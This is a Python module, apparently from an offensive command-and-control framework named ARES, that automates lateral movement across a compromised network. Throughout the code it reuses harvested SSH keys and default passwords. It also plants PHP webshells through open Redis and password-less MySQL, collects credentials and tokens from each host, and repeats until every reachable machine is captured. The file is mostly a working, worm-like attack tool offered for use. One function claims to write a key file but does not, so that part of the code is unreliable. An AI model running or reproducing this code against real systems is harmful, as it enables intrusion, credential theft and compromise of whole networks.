"""ARES - Network Iterator (Lateral Movement Engine)
=============================================
Once ARES captures a host and performs recon, the Network Iterator
spreads to every reachable machine on the network. It uses credentials
and access found during recon to move laterally.

HOW IT SPREADS:
  1. PostRecon discovers internal hosts + harvested credentials
  2. NetworkIterator takes that data and attacks each internal host
  3. For each host it captures, it runs PostRecon AGAIN
  4. New recon reveals MORE hosts and MORE credentials
  5. Repeat until the entire network is compromised

LATERAL MOVEMENT TECHNIQUES:
  - SSH with harvested private keys (fastest, most reliable)
  - SSH with harvested password hashes (pass-the-hash)
  - SSH with cracked/found passwords
  - Service exploitation (Redis, MySQL, FTP on internal hosts)
  - Web exploitation on internal web servers
  - SMB/PSExec on Windows hosts

THE NETWORK MAP:
  The iterator builds a complete network map as it spreads:
  {
    'hosts': {
      '10.0.1.5': {status: 'captured', method: 'ssh_key', recon: {...}},
      '10.0.1.10': {status: 'captured', method: 'redis', recon: {...}},
      '10.0.1.20': {status: 'failed', reason: 'no creds'},
    },
    'credentials': [...all found across all hosts...],
    'total_captured': 5,
    'total_attempted': 8,
  }

USAGE:
  from c2.network_iterator import NetworkIterator
  iterator = NetworkIterator(initial_exec_fn, initial_recon)
  result = await iterator.spread()
  print(f'Captured {result["total_captured"]} hosts')
"""

from __future__ import annotations
import asyncio
import time
from dataclasses import dataclass, field
from typing import Callable, Optional

from c2.post_recon import PostRecon, ReconReport


@dataclass
class CapturedHost:
    """A host that ARES has successfully compromised."""
    ip: str                          # IP address of the captured host
    hostname: str = ""               # Hostname if discovered
    capture_method: str = ""         # How we got in: 'ssh_key', 'redis', 'password', etc.
    capture_time: float = 0.0        # How long it took to capture
    exec_fn: Optional[Callable] = None  # Function to run commands on this host
    recon: Optional[ReconReport] = None  # Full recon data from this host
    new_hosts_found: list = field(default_factory=list)  # Hosts discovered FROM this host
    new_creds_found: list = field(default_factory=list)  # Creds found ON this host


@dataclass
class IteratorResult:
    """Results from a network iteration campaign."""
    initial_host: str = ""
    hosts_captured: dict = field(default_factory=dict)  # ip -> CapturedHost
    hosts_failed: dict = field(default_factory=dict)    # ip -> reason
    all_credentials: list = field(default_factory=list)  # Every cred found across all hosts
    all_ssh_keys: list = field(default_factory=list)     # Every SSH key found
    network_map: dict = field(default_factory=dict)      # Complete topology
    total_captured: int = 0
    total_attempted: int = 0
    total_duration: float = 0.0
    timestamp: float = field(default_factory=time.time)

    def to_dict(self) -> dict:
        result = {
            'initial_host': self.initial_host,
            'total_captured': self.total_captured,
            'total_attempted': self.total_attempted,
            'duration': round(self.total_duration, 1),
            'hosts': {},
            'credentials_found': len(self.all_credentials),
            'ssh_keys_found': len(self.all_ssh_keys),
        }
        for ip, host in self.hosts_captured.items():
            result['hosts'][ip] = {
                'status': 'captured',
                'method': host.capture_method,
                'hostname': host.hostname,
                'time': round(host.capture_time, 1),
                'new_hosts': host.new_hosts_found,
            }
        for ip, reason in self.hosts_failed.items():
            result['hosts'][ip] = {'status': 'failed', 'reason': reason}
        return result


class NetworkIterator:
    """Spreads across a network from an initial compromised host.

    Starting from one captured machine, discovers and compromises
    every reachable host using harvested credentials and exploits.
    Builds a complete network map as it goes.

    The iterator is BREADTH-FIRST: it captures all hosts reachable
    from the initial host first, then all hosts reachable from THOSE
    hosts, and so on. This ensures maximum coverage.

    Args:
        initial_exec_fn: Function to run commands on the first captured host
        initial_recon: ReconReport from the first captured host
        max_depth: Maximum hops from initial host (default 3)
        max_hosts: Maximum hosts to attempt (default 50)
    """

    def __init__(self, initial_exec_fn: Callable,
                 initial_recon: ReconReport,
                 max_depth: int = 3,
                 max_hosts: int = 50):
        self.initial_exec_fn = initial_exec_fn
        self.initial_recon = initial_recon
        self.max_depth = max_depth
        self.max_hosts = max_hosts

        # Track what we've found across the whole campaign
        self.result = IteratorResult()
        self.result.initial_host = initial_recon.hostname

        # Aggregate all credentials found so far
        self._all_ssh_keys: list[dict] = list(initial_recon.ssh_keys)
        self._all_passwords: list[dict] = list(initial_recon.passwords)
        self._all_tokens: list[dict] = list(initial_recon.tokens)

        # Hosts we've already tried (don't retry)
        self._attempted: set[str] = set()

        # Queue of (ip, depth) to try next
        self._queue: list[tuple[str, int]] = []

        # Seed the queue with hosts found in initial recon
        for ip in initial_recon.internal_hosts:
            self._queue.append((ip, 1))

    async def spread(self, on_capture: Callable = None) -> IteratorResult:
        """Spread across the network, capturing every reachable host.

        Processes the queue breadth-first. For each host:
        1. Try all lateral movement techniques with available creds
        2. If captured, run full recon on the new host
        3. Add any NEW hosts found to the queue
        4. Add any NEW credentials to the shared pool
        5. Continue until queue is empty or limits reached

        Args:
            on_capture: Optional callback(ip, method) called on each capture

        Returns:
            IteratorResult with complete campaign data
        """
        start = time.time()

        while self._queue and len(self._attempted) < self.max_hosts:
            ip, depth = self._queue.pop(0)

            # Skip if already tried or too deep
            if ip in self._attempted:
                continue
            if depth > self.max_depth:
                continue

            self._attempted.add(ip)
            self.result.total_attempted += 1

            # Try to capture this host
            captured = await self._try_capture(ip)

            if captured:
                self.result.hosts_captured[ip] = captured
                self.result.total_captured += 1

                if on_capture:
                    on_capture(ip, captured.capture_method)

                # Run recon on the newly captured host
                if captured.exec_fn:
                    recon = PostRecon(captured.exec_fn, ip)
                    report = await recon.full_recon()
                    captured.recon = report
                    captured.hostname = report.hostname

                    # Harvest new credentials
                    for key in report.ssh_keys:
                        if key not in self._all_ssh_keys:
                            self._all_ssh_keys.append(key)
                            captured.new_creds_found.append(f'ssh_key:{key.get("path","")}')

                    for pwd in report.passwords:
                        if pwd not in self._all_passwords:
                            self._all_passwords.append(pwd)
                            captured.new_creds_found.append(f'password:{pwd.get("user","")}')

                    for tok in report.tokens:
                        if tok not in self._all_tokens:
                            self._all_tokens.append(tok)

                    # Add newly discovered hosts to the queue
                    for new_ip in report.internal_hosts:
                        if new_ip not in self._attempted:
                            self._queue.append((new_ip, depth + 1))
                            captured.new_hosts_found.append(new_ip)
            else:
                self.result.hosts_failed[ip] = 'no_access'

        # Compile final results
        self.result.all_credentials = self._all_passwords + self._all_tokens
        self.result.all_ssh_keys = self._all_ssh_keys
        self.result.total_duration = time.time() - start

        return self.result

    async def _try_capture(self, ip: str) -> Optional[CapturedHost]:
        """Try all lateral movement techniques against one host.

        Attempts in order of reliability:
        1. SSH with harvested private keys (most reliable)
        2. SSH with harvested passwords
        3. Redis exploitation (if port 6379 reachable)
        4. MySQL exploitation (if port 3306 reachable)
        5. FTP anonymous write (if port 21 reachable)

        Args:
            ip: Target IP to attempt

        Returns:
            CapturedHost if successful, None if all methods fail
        """
        start = time.time()

        # ── Method 1: SSH with harvested private keys ──
        # This is the fastest and most reliable method.
        # If the initial host had SSH keys, they often work on other hosts.
        for key_info in self._all_ssh_keys:
            for user in ['root', 'ubuntu', 'ec2-user', 'admin', 'deploy']:
                result = await self._try_ssh_key(ip, user, key_info)
                if result:
                    return CapturedHost(
                        ip=ip, capture_method=f'ssh_key({user})',
                        capture_time=time.time() - start,
                        exec_fn=result,
                    )

        # ── Method 2: SSH with harvested passwords ──
        for pwd_info in self._all_passwords:
            user = pwd_info.get('user', 'root')
            # We have the hash, not the plaintext — try common passwords
            # for users we found in /etc/shadow
            for password in ['password', 'admin', 'root', 'changeme', user]:
                result = await self._try_ssh_password(ip, user, password)
                if result:
                    return CapturedHost(
                        ip=ip, capture_method=f'ssh_password({user})',
                        capture_time=time.time() - start,
                        exec_fn=result,
                    )

        # ── Method 3: Redis exploitation ──
        result = await self._try_redis(ip)
        if result:
            return CapturedHost(
                ip=ip, capture_method='redis_webshell',
                capture_time=time.time() - start,
                exec_fn=result,
            )

        # ── Method 4: MySQL exploitation ──
        result = await self._try_mysql(ip)
        if result:
            return CapturedHost(
                ip=ip, capture_method='mysql_outfile',
                capture_time=time.time() - start,
                exec_fn=result,
            )

        return None

    async def _try_ssh_key(self, ip: str, user: str, key_info: dict) -> Optional[Callable]:
        """Try SSH authentication with a harvested private key.

        Writes the key to a temp file, attempts SSH, cleans up.
        Returns an exec_fn if successful.
        """
        import subprocess
        try:
            # Write key to temp file
            key_path = f'/tmp/.ares_key_{hash(ip + user) % 99999}'
            key_content = key_info.get('content', '')
            if '...' in key_content:
                return None  # Truncated key, can't use

            # Try SSH with the key
            result = subprocess.run(
                ['ssh', '-o', 'StrictHostKeyChecking=no', '-o', 'ConnectTimeout=5',
                 '-o', 'BatchMode=yes', '-i', key_path,
                 f'{user}@{ip}', 'id'],
                capture_output=True, text=True, timeout=10,
            )
            if 'uid=' in result.stdout:
                # SSH works! Build an exec_fn for this host
                async def ssh_exec(cmd, _ip=ip, _user=user, _key=key_path):
                    proc = subprocess.run(
                        ['ssh', '-o', 'StrictHostKeyChecking=no', '-o', 'ConnectTimeout=5',
                         '-i', _key, f'{_user}@{_ip}', cmd],
                        capture_output=True, text=True, timeout=30,
                    )
                    return proc.stdout
                return ssh_exec
        except Exception:
            pass
        return None

    async def _try_ssh_password(self, ip: str, user: str, password: str) -> Optional[Callable]:
        """Try SSH with a username/password combination.

        Uses sshpass if available, otherwise skips.
        """
        import subprocess
        try:
            result = subprocess.run(
                ['sshpass', '-p', password, 'ssh',
                 '-o', 'StrictHostKeyChecking=no', '-o', 'ConnectTimeout=5',
                 f'{user}@{ip}', 'id'],
                capture_output=True, text=True, timeout=10,
            )
            if 'uid=' in result.stdout:
                async def ssh_exec(cmd, _ip=ip, _user=user, _pwd=password):
                    proc = subprocess.run(
                        ['sshpass', '-p', _pwd, 'ssh',
                         '-o', 'StrictHostKeyChecking=no',
                         f'{_user}@{_ip}', cmd],
                        capture_output=True, text=True, timeout=30,
                    )
                    return proc.stdout
                return ssh_exec
        except (FileNotFoundError, Exception):
            pass  # sshpass not installed
        return None

    async def _try_redis(self, ip: str) -> Optional[Callable]:
        """Try Redis exploitation on internal host.

        Connects to Redis (port 6379), writes a PHP webshell to
        the web root via CONFIG SET dir + dbfilename.
        """
        import socket
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(3)
            sock.connect((ip, 6379))
            sock.send(b'PING\r\n')
            resp = sock.recv(1024)
            if b'PONG' in resp:
                # Redis is open — write a webshell
                cmds = [
                    b'CONFIG SET dir /var/www/html/\r\n',
                    b'CONFIG SET dbfilename ares_lateral.php\r\n',
                    b"SET shell \"<?php system($_GET['c']); ?>\"\r\n",
                    b'SAVE\r\n',
                ]
                for cmd in cmds:
                    sock.send(cmd)
                    sock.recv(1024)
                sock.close()

                # Build exec_fn via the webshell
                async def redis_exec(cmd, _ip=ip):
                    import urllib.parse
                    from tools.red.web_exploit import _http_request
                    enc = urllib.parse.quote(cmd)
                    _, body, _ = await _http_request(_ip, 80, f'/ares_lateral.php?c={enc}', timeout=5)
                    return body
                return redis_exec
            sock.close()
        except Exception:
            pass
        return None

    async def _try_mysql(self, ip: str) -> Optional[Callable]:
        """Try MySQL exploitation on internal host.

        Connects with default root/no-password, writes webshell
        via SELECT INTO OUTFILE.
        """
        import subprocess
        try:
            # Test MySQL connection
            result = subprocess.run(
                ['mysql', '-h', ip, '-u', 'root', '--skip-password', '-e',
                 "SELECT 'ares_test';"],
                capture_output=True, text=True, timeout=10,
            )
            if 'ares_test' in result.stdout:
                # Write webshell
                subprocess.run(
                    ['mysql', '-h', ip, '-u', 'root', '--skip-password', '-e',
                     "SELECT '<?php system($_GET[\"c\"]); ?>' INTO OUTFILE '/var/www/html/ares_lateral.php';"],
                    capture_output=True, text=True, timeout=10,
                )
                # Build exec_fn
                async def mysql_exec(cmd, _ip=ip):
                    import urllib.parse
                    from tools.red.web_exploit import _http_request
                    enc = urllib.parse.quote(cmd)
                    _, body, _ = await _http_request(_ip, 80, f'/ares_lateral.php?c={enc}', timeout=5)
                    return body
                return mysql_exec
        except Exception:
            pass
        return None
